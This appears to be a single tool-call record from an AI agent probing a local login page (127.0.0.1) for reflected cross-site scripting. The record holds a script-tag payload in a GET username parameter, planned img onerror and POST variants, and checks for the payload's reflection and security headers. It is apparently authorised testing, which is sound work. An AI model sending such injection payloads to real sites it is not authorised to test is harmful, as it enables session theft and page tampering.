# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 检查GET参数注入script标签是否被原样回显","directly_call_identifier":"login_xss_get_script_tag","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"keyword":"\u003cscript\u003e","method":"GET","query-params":"username=\u003cscript\u003ealert(document.domain)\u003c/script\u003e\u0026password=test","regexp-match":"\u003cscript\u003ealert\\(document\\.domain\\)\u003c/script\u003e|\u003cimg src=x onerror=alert\\(1\\)\u003e|Content-Security-Policy|X-XSS-Protection","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32790/accounts/login"},"next_movements":[{"id":"login_xss_get_script","op":"doing"},{"content":"向登录页GET参数注入img onerror payload并检查回显","id":"login_xss_get_img","op":"add"},{"content":"向登录页POST username字段注入script标签payload并检查回显","id":"login_xss_post_script","op":"add"},{"content":"向登录页POST username字段注入img onerror payload并检查回显","id":"login_xss_post_img","op":"add"}]}
```

